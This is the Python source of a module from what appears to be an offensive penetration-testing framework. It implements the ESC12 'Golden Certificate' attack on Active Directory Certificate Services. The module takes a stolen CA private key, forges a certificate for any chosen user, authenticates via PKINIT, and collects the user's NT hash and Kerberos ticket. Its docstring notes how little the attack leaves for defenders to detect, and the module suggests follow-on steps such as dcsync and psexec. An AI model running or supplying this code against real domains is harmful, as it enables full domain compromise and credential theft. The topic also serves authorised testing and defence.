"""
winxploit.modules.ad.adcs.esc12 - ESC12: CA Private Key Access
================================================================

Exploits **ESC12** -- direct access to the Certificate Authority's
PKCS#12 (.pfx) private key file, which enables the attacker to forge
arbitrary certificates (the "Golden Certificate" attack).

**Vulnerability conditions**:

1. The CA's private key is stored in a PKCS#12 file that the attacker
   can access (e.g., on a file share, backup, or through CA host
   compromise).
2. The attacker has the PKCS#12 file and its password (or the key is
   stored in a DPAPI-protected blob on a compromised host).

**Attack flow**:

1. Obtain the CA's PKCS#12 private key file (through backup theft,
   DPAPI extraction, or direct CA host compromise).
2. Use ``certipy forge`` to create a certificate for any user, signed
   by the stolen CA key.
3. Authenticate with the forged certificate via PKINIT.

This is the most powerful ADCS attack -- a CA private key compromise is
equivalent to full domain compromise, as the attacker can issue valid
certificates for any identity indefinitely.

**OPSEC Considerations**:

- Forged certificates are indistinguishable from legitimate ones unless
  the CA database is audited for the serial number.
- No enrollment event is generated on the CA (the certificate is forged
  offline).
- OPSEC rating: LOW (certificate is forged offline, authentication is
  standard PKINIT).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)


class ESC12Module(BaseModule):
    """Exploit ESC12: use a stolen CA PKCS#12 private key to forge
    certificates for any domain user (Golden Certificate).

    Typical usage::

        use ad/adcs/esc12
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set CA_PFX /path/to/ca.pfx
        set TARGET_USER administrator@corp.local
        run
    """

    name = "ad/adcs/esc12"
    description = (
        "ESC12 -- Golden Certificate attack using stolen CA PKCS#12 "
        "private key to forge certificates for any user"
    )
    authors = [
        "Benjamin Delpy (Mimikatz CA export)",
        "Will Schroeder (Certified Pre-Owned)",
        "Oliver Lyak (Certipy forge)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "PKINIT authentication events (4768, 4769) -- no enrollment event",
        "Certificate serial number may not exist in CA database",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="CA_PFX",
            description="Path to the CA's PKCS#12 (.pfx) private key file",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user UPN to forge certificate for",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SUBJECT",
            description="Custom subject DN for the forged certificate",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="ISSUER",
            description="Issuer DN (defaults to CA subject)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="SERIAL",
            description="Certificate serial number (defaults to random)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="OUTPUT_PFX",
            description="Output path for the forged certificate PFX",
            option_type=OptionType.PATH,
            required=False,
        )

    async def check(self, session: Any) -> CheckResult:
        """Check if the CA PFX file is accessible and valid."""
        ca_pfx = self.get_option("CA_PFX")
        s_ca_pfx = sanitize_command_arg(ca_pfx)

        try:
            result = await session.execute(
                f"python3 -c \""
                f"import os; "
                f"exists = os.path.isfile('{s_ca_pfx}'); "
                f"size = os.path.getsize('{s_ca_pfx}') if exists else 0; "
                f"print(f'exists={{exists}} size={{size}}')"
                f"\""
            )
            stdout = result.stdout if hasattr(result, "stdout") else str(result)

            if "exists=True" in stdout:
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"CA PFX file found at '{ca_pfx}'; "
                        f"Golden Certificate attack is possible"
                    ),
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"CA PFX file not found at '{ca_pfx}'",
                requirements=[f"CA PKCS#12 private key file at '{ca_pfx}'"],
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute Golden Certificate: forge and authenticate."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_pfx = self.get_option("CA_PFX")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        rhost = self.get_option("RHOST")
        subject = self.get_option("SUBJECT")
        issuer = self.get_option("ISSUER")
        serial = self.get_option("SERIAL")
        output_pfx = self.get_option("OUTPUT_PFX")

        output_lines.append("=" * 72)
        output_lines.append("  ESC12 -- Golden Certificate Attack")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {rhost}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  CA PFX:        {ca_pfx}")
        output_lines.append(f"  Target user:   {target_user}")
        output_lines.append("")

        wrapper = CertipyWrapper(
            target=rhost,
            domain=domain,
            username="",
        )

        try:
            # Step 1: Forge certificate
            output_lines.append("[*] Step 1: Forging certificate with CA private key ...")
            output_lines.append(f"[*]   CA PFX: {ca_pfx}")
            output_lines.append(f"[*]   UPN:    {target_user}")

            forge_result = await wrapper.forge(
                session,
                ca_pfx=ca_pfx,
                upn=target_user,
                subject=subject,
                issuer=issuer,
                serial=serial,
                out=output_pfx,
            )

            if not forge_result.success or not forge_result.pfx_path:
                return ModuleResult.failure(
                    error=(
                        f"Certificate forging failed: "
                        f"{'; '.join(forge_result.errors) or 'Unknown'}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Certificate forged successfully!")
            output_lines.append(f"[+]   PFX: {forge_result.pfx_path}")
            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=forge_result.pfx_path,
                action=ArtifactAction.CREATED,
                description=f"Golden Certificate for {target_user}",
            ))
            output_lines.append("")

            # Step 2: Authenticate
            output_lines.append("[*] Step 2: Authenticating with forged certificate ...")
            auth_result = await wrapper.auth(
                session,
                pfx=forge_result.pfx_path,
                domain=domain,
                dc_ip=rhost,
            )

            if auth_result.success:
                output_lines.append("[+] PKINIT authentication successful!")
                if auth_result.nt_hash:
                    output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or target_user,
                        value=auth_result.nt_hash,
                        source="ESC12 Golden Certificate",
                    ))
                if auth_result.ccache_path:
                    output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description=f"TGT for {target_user}",
                    ))
            else:
                output_lines.append("[-] PKINIT authentication failed")

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC12 RESULTS -- GOLDEN CERTIFICATE")
            output_lines.append("=" * 72)
            output_lines.append(f"  Forged cert:  {forge_result.pfx_path}")
            output_lines.append(
                f"  PKINIT auth:  {'Success' if auth_result.success else 'Failed'}"
            )
            if auth_result.nt_hash:
                output_lines.append(f"  NT hash:      {auth_result.nt_hash}")
            output_lines.append("")
            output_lines.append("  [!] The CA private key is compromised.")
            output_lines.append("  [!] Certificates can be forged for ANY user indefinitely.")
            output_lines.append("  [!] Remediation requires CA key rotation.")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC12 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC12",
                "ca_pfx": ca_pfx,
                "target_user": target_user,
                "forged_pfx": forge_result.pfx_path,
                "pkinit_success": auth_result.success,
                "nt_hash": auth_result.nt_hash,
                "golden_certificate": True,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )
